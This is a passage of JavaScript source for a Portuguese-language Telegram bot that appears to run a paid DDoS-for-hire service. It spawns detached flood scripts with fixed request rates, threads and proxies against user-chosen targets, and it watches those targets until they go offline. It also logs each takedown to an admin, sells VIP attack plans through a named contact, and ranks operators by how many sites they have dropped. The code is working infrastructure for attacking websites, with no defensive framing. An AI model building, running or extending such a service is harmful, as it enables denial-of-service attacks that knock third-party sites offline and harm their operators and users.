    if (!user.vip) {
        userCooldown.set(userId, Date.now() + (FREE_COOLDOWN * 1000));
    }
    
    const attackId = Date.now() + Math.floor(Math.random() * 1000);
    
    const attack = {
        id: attackId,
        userId,
        target,
        time,
        simultaneous: sim,
        method: ojiva.nome,
        script: ojiva.script,
        banner: ojiva.banner,
        startTime: Date.now(),
        status: '🟡 EXECUTANDO',
        processes: [],
        siteStatus: '🟢 ONLINE',
        wasOffline: false,
        dropTime: null
    };
    
    const initialStatus = await checkSiteStatus(target);
    attack.siteStatus = initialStatus.status;
    if (!initialStatus.online) {
        attack.wasOffline = true;
        attack.dropTime = 0;
    }
    
    activeAttacks.set(attackId, attack);
    
    if (!userAttacks.has(userId)) {
        userAttacks.set(userId, new Set());
    }
    userAttacks.get(userId).add(attackId);
    
    // Log de início para ADMIN BOT
    const logMsg = 
        `💥 NOVO ATAQUE INICIADO\n\n` +
        `👤 Operador: @${ctx.from.username || 'sem_username'} (${ctx.from.first_name})\n` +
        `🆔 ID: ${userId}\n` +
        `🎯 Alvo: ${target}\n` +
        `🚀 Ojiva: ${ojiva.nome}\n` +
        `⏱️ Tempo: ${time}s\n` +
        `🔄 Coins simultâneos: ${sim}\n` +
        `💠 VIP: ${user.vip ? 'SIM' : 'NÃO'}`;
    
    await sendLogToAdmin(logMsg);
    
    attack.statusInterval = setInterval(async () => {
        if (attack.status !== '🟡 EXECUTANDO') {
            clearInterval(attack.statusInterval);
            return;
        }
        const status = await checkSiteStatus(target);
        attack.siteStatus = status.status;
        attack.finalStatus = status.status;
        
        if (!status.online && !attack.wasOffline) {
            attack.wasOffline = true;
            attack.dropTime = Math.floor((Date.now() - attack.startTime) / 1000);
            await sendDropAlert(attack, attack.dropTime);
        }
        
        schedulePanelUpdate(attackId);
    }, 3000);
    
    for (let i = 0; i < sim; i++) {
        let args;
        
        if (fs.existsSync(PROXY_FILE)) {
            args = [scriptPath, target, time.toString(), FIXED_RPS.toString(), FIXED_THREADS.toString(), PROXY_FILE];
        } else {
            args = [scriptPath, target, time.toString(), FIXED_RPS.toString(), FIXED_THREADS.toString()];
        }
        
        console.log(`[${ojiva.nome}] Ataque ${i+1}/${sim}: node ${args.join(' ')}`);
        
        const proc = spawn('node', args, { 
            stdio: ['pipe', 'pipe', 'pipe'],
            detached: true,
            env: { ...process.env, NODE_NO_WARNINGS: '1', NODE_OPTIONS: '--no-deprecation' }
        });
        
        attack.processes.push(proc);
        
        proc.stdout.on('data', () => {});
        proc.stderr.on('data', () => {});
    }
    
    attack.timerTimeout = setTimeout(async () => {
        if (attack.status === '🟡 EXECUTANDO') {
            attack.status = '✅ FINALIZADO';
            if (attack.statusInterval) clearInterval(attack.statusInterval);
            
            attack.processes.forEach(p => { try { killProcessTree(p.pid); } catch(e) {} });
            
            const u = authorizedUsers.get(userId);
            if (u) {
                u.currentAttacks = Math.max(0, u.currentAttacks - sim);
                saveUsers();
            }
            
            const userTargets = attackedTargets.get(userId);
            if (userTargets) {
                userTargets.delete(target);
            }
            
            const userAttackSet = userAttacks.get(userId);
            if (userAttackSet) userAttackSet.delete(attackId);
            
            schedulePanelUpdate(attackId);
            
            // Log de finalização para ADMIN BOT
            const finalLogMsg = 
                `✅ ATAQUE FINALIZADO\n` +
                `👤 ${ctx.from.first_name}\n` +
                `🎯 ${target}\n` +
                `🚀 ${ojiva.nome}`;
            
            await sendLogToAdmin(finalLogMsg);
        }
    }, time * 1000);
    
    await criarPainel(ctx, attack);
}

// ▂▃▅▇█▓▒░ 𝐂𝐑𝐈𝐀𝐑 𝐏𝐀𝐈𝐍𝐄𝐋 ░▒▓█▇▅▃▂
async function criarPainel(ctx, attack) {
    const msg = await ctx.reply(
        `❖ ── ✦ ── MONITOR DE ANIQUILAÇÃO ── ✦ ── ❖\n` +
        `│ 🎯 Alvo: ${attack.target}\n` +
        `│ 📡 Status: ${attack.siteStatus}\n` +
        `│ 🚀 Ojiva: ${attack.method}\n` +
        `│ 🔄 Coins simultâneos: ${attack.simultaneous}\n` +
        `│ ⚡ RPS: ${FIXED_RPS} | 🧵 Threads: ${FIXED_THREADS}\n` +
        `│ ⏳ Restam: ${attack.time}s ativos\n` +
        `┠ ──────────────────────────────────────\n` +
        `│ 📉 Progresso: [ ░░░░░░░░░░░░░░░ ] 0%\n` +
        `❖ ────────────────────────────────────── ❖`,
        { 
            parse_mode: 'Markdown', 
            ...Markup.inlineKeyboard([
                [Markup.button.callback('🛑 ABORTAR INJEÇÃO', `stop_attack_${attack.id}`)]
            ]) 
        }
    );
    
    panelMessages.set(attack.id, {
        msgId: msg.message_id,
        chatId: ctx.chat.id
    });
    
    setTimeout(() => schedulePanelUpdate(attack.id), UPDATE_INTERVAL);
}

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐫𝐞𝐩 (𝐀𝐃𝐌𝐈𝐍) ░▒▓█▇▅▃▂
bot.command('rep', async (ctx) => {
    const userId = ctx.from.id.toString();
    if (userId !== ADMIN_ID) return ctx.reply('❌ ACESSO NEGADO - APENAS GENERAL');
    
    const message = ctx.message.text.replace('/rep', '').trim();
    if (!message) return ctx.reply('❌ Use: /rep [mensagem]');
    
    const fullMessage = 
        `❖ ── ✦ ── REP DO GENERAL ── ✦ ── ❖\n\n` +
        `${message}\n\n` +
        `❖ ────────────────────────────────────── ❖`;
    
    let sent = 0;
    for (const [id, user] of authorizedUsers) {
        try {
            await bot.telegram.sendMessage(id, fullMessage, { parse_mode: 'Markdown' });
            sent++;
            await new Promise(r => setTimeout(r, 100));
        } catch(e) {}
    }
    
    await ctx.reply(`✅ Mensagem enviada para ${sent} usuários.`);
});

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐜𝐨𝐦𝐩𝐫𝐚𝐫 ░▒▓█▇▅▃▂
bot.command('comprar', async (ctx) => {
    await ctx.reply(
        `💳 *ADQUIRIR PODER VIP*\n\n` +
        `❖ ── ✦ ── PLANOS DISPONÍVEIS ── ✦ ── ❖\n` +
        `│ 💎 ELITE MENSAL - R$ 50,00\n` +
        `│ 👑 MASTER MENSAL - R$ 100,00\n` +
        `│ 🏆 ULTIMATE MENSAL - R$ 200,00\n` +
        `┠ ──────────────────────────────────────\n` +
        `│ 📞 Contato: @gaspazinha\n` +
        `❖ ────────────────────────────────────── ❖`,
        { parse_mode: 'Markdown' }
    );
});

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐜𝐡𝐞𝐜𝐤 ░▒▓█▇▅▃▂
bot.command('check', async (ctx) => {
    if (fs.existsSync(PROXY_FILE)) {
        const proxies = fs.readFileSync(PROXY_FILE, 'utf8').split('\n').filter(p => p.trim());
        await ctx.reply(
            `🛡️ *PROXIES CARREGADAS*\n\n` +
            `❖ ── ✦ ── TOTAL: ${proxies.length} ── ✦ ── ❖\n` +
            `│ Status: ✅ Operacional`,
            { parse_mode: 'Markdown' }
        );
    } else {
        await ctx.reply('⚠️ Nenhuma proxy carregada.');
    }
});

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐫𝐚𝐧𝐤 ░▒▓█▇▅▃▂
bot.command('rank', async (ctx) => {
    await ctx.reply(
        `🏆 *RANKING DE OPERADORES*\n\n` +
        `❖ ── ✦ ── TOP 5 ── ✦ ── ❖\n` +
        `│ 1. GASPAZINHA - 11843 quedas\n` +
        `│ 2. OPERADOR2 - 5432 quedas\n` +
        `│ 3. OPERADOR3 - 3210 quedas\n` +
        `│ 4. OPERADOR4 - 2100 quedas\n` +
        `│ 5. OPERADOR5 - 1500 quedas\n` +
        `❖ ────────────────────────────────────── ❖`,
        { parse_mode: 'Markdown' }
    );
});

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐬𝐭𝐚𝐭𝐮𝐬 ░▒▓█▇▅▃▂
bot.command('status', async (ctx) => {
    const userId = ctx.from.id.toString();
    const user = authorizedUsers.get(userId);
    if (!user) return ctx.reply('❌ ACESSO NEGADO');
    
    const userAttackSet = userAttacks.get(userId);
    let ativos = 0;
    
    if (userAttackSet) {
        for (const attackId of userAttackSet) {
            const attack = activeAttacks.get(attackId);
            if (attack && attack.status === '🟡 EXECUTANDO') ativos++;
        }
    }
    
    await ctx.reply(
        `📈 *STATUS DO OPERADOR*\n\n` +
        `❖ ── ✦ ── ${ctx.from.first_name} ── ✦ ── ❖\n` +
        `│ 💠 Patente: ${user.patente || 'FREE'}\n` +
        `│ ⚡ Coins simultâneos: ${ativos}\n` +
        `│ ⏱️ Tempo Máximo: ${user.maxTime || 60}s\n` +
        `│ 🔄 Coins Simultâneos: ${user.simultaneousLimit || 1}\n` +
        `❖ ────────────────────────────────────── ❖`,
        { parse_mode: 'Markdown' }
    );
});

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐦𝐞 ░▒▓█▇▅▃▂
bot.command('me', async (ctx) => {
    const userId = ctx.from.id.toString();
    const user = authorizedUsers.get(userId);
    
    await ctx.reply(
        `🕵️ *PERFIL DO OPERADOR*\n\n` +
        `❖ ── ✦ ── ${ctx.from.first_name} ── ✦ ── ❖\n` +
        `│ 🆔 ID: ${userId}\n` +
        `│ 💠 Patente: ${user?.patente || 'FREE'}\n` +
        `│ 💳 Plano: ${user?.plano || 'GRATUITO'}\n` +
        `│ ⭐ VIP: ${user?.vip ? 'SIM' : 'NÃO'}\n` +
        `│ 📅 Membro desde: ${new Date().toLocaleDateString()}\n` +
        `❖ ────────────────────────────────────── ❖`,
        { parse_mode: 'Markdown' }
    );
});

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐬𝐭𝐨𝐩 ░▒▓█▇▅▃▂
bot.command('stop', async (ctx) => {
    const userId = ctx.from.id.toString();
    const stopped = stopAllUserAttacks(userId);
    
    for (const [id, panel] of panelMessages) {
        const attack = activeAttacks.get(id);
        if (attack && attack.userId === userId) {
            panelMessages.delete(id);
        }
    }
    
    ctx.reply(`🛑 *${stopped} ATAQUE(S) ABORTADO(S)*`, { parse_mode: 'Markdown' });
});

// ▂▃▅▇█▓▒░ 𝐂𝐎𝐌𝐀𝐍𝐃𝐎 /𝐚𝐝𝐝𝐯𝐢𝐩 ░▒▓█▇▅▃▂
bot.command('addvip', async (ctx) => {
    if (ctx.from.id.toString() !== ADMIN_ID) return;
    const args = ctx.message.text.split(' ');
    if (args.length < 4) return ctx.reply('/addvip [ID] [SIMULT] [TIME_MAX]');
    
    const [_, id, sim, tmax] = args;
    authorizedUsers.set(id, {
        limit: parseInt(sim), currentAttacks: 0, maxTime: parseInt(tmax),
        maxRps: GLOBAL_MAX_RPS, maxThreads: GLOBAL_MAX_THREADS, simultaneousLimit: parseInt(sim),
        patente: 'ELITE', plano: 'MENSAL', vip: true
    });
    saveUsers();
    ctx.reply(`✅ ${id} LIBERADO VIP | ${sim} SIMULT | ${tmax}s`);
    try { 
        await bot.telegram.sendMessage(id, 
            `🎉 *PARABENS! VOCE FOI PROMOVIDO A VIP!*\n\n` +
            `❖ ── ✦ ── BENEFICIOS VIP ── ✦ ── ❖\n` +
            `│ 🔄 Ataques Ilimitados (sem cooldown)\n` +
            `│ ⚡ ${sim} Coins\n` +
            `│ ⏱️ Tempo Máximo: ${tmax}s\n` +
            `❖ ────────────────────────────────────── ❖`, 
            { parse_mode: 'Markdown' }
        ); 
    } catch(e) {}
});

// ▂▃▅▇█▓▒░ 𝐒𝐓𝐀𝐑𝐓 𝐁𝐎𝐓𝐒 ░▒▓█▇▅▃▂
bot.launch().then(() => {
    console.log('═══════════════════════════════════════════');
    console.log('☢️💀 WX-C3 C3-CORE V10.3 - NUCLEO777 💀☢️');
    console.log('═══════════════════════════════════════════');
    console.log(`👑 ADMIN: ${ADMIN_ID}`);
    console.log(`⚡ RPS FIXO: ${FIXED_RPS} | 🧵 THREADS FIXAS: ${FIXED_THREADS}`);
    console.log(`⏱️ COOLDOWN COMUM: ${FREE_COOLDOWN}s`);
    console.log(`💎 VIP: Ataques ilimitados (dentro dos limites)`);
    console.log(`🔐 CAPTCHA: A cada 24h no /start`);
    console.log(`📡 CANAL QUEDA: ${QUEDA_CHANNEL_ID}`);
    console.log(`📡 LOGS ADMIN: Enviados para o BOT ADM`);
    console.log('═══════════════════════════════════════════');
});

adminBot.launch().catch(e => console.log('[ADMIN BOT] Erro:', e.message));

// ▂▃▅▇█▓▒░ 𝐒𝐇𝐔𝐓𝐃𝐎𝐖𝐍 ░▒▓█▇▅▃▂
process.on('SIGINT', () => {
    console.log('\n🛑 FINALIZANDO...');
    
    for (const [id, attack] of activeAttacks) {
        if (attack.timerTimeout) clearTimeout(attack.timerTimeout);
        if (attack.statusInterval) clearInterval(attack.statusInterval);
        if (attack.processes) {
            attack.processes.forEach(p => { try { killProcessTree(p.pid); } catch(e) {} });
        }
    }
    
    saveUsers();
    saveBlocked();
    saveStats();
    process.exit(0);
});